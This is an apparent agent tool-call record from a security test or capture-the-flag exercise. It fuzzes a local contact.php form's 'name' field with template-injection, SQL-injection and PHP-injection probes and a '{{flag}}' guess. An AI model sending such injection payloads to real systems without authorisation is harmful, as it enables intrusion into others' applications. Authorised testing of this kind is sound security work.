# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"form":{"email":"test@test.com","message":"hello","name":"{{params(p)}}"},"fuzztag":true,"max-requests":6,"method":"POST","url":"http://127.0.0.1:32882/contact.php","variables":{"p":["{{7*7}}","${7*7}","\u003c%= 7*7 %\u003e","test' or '1'='1","\u003c?php echo 'pwn'; ?\u003e","{{flag}}"]}},"identifier":"contact_injection_test"}
```

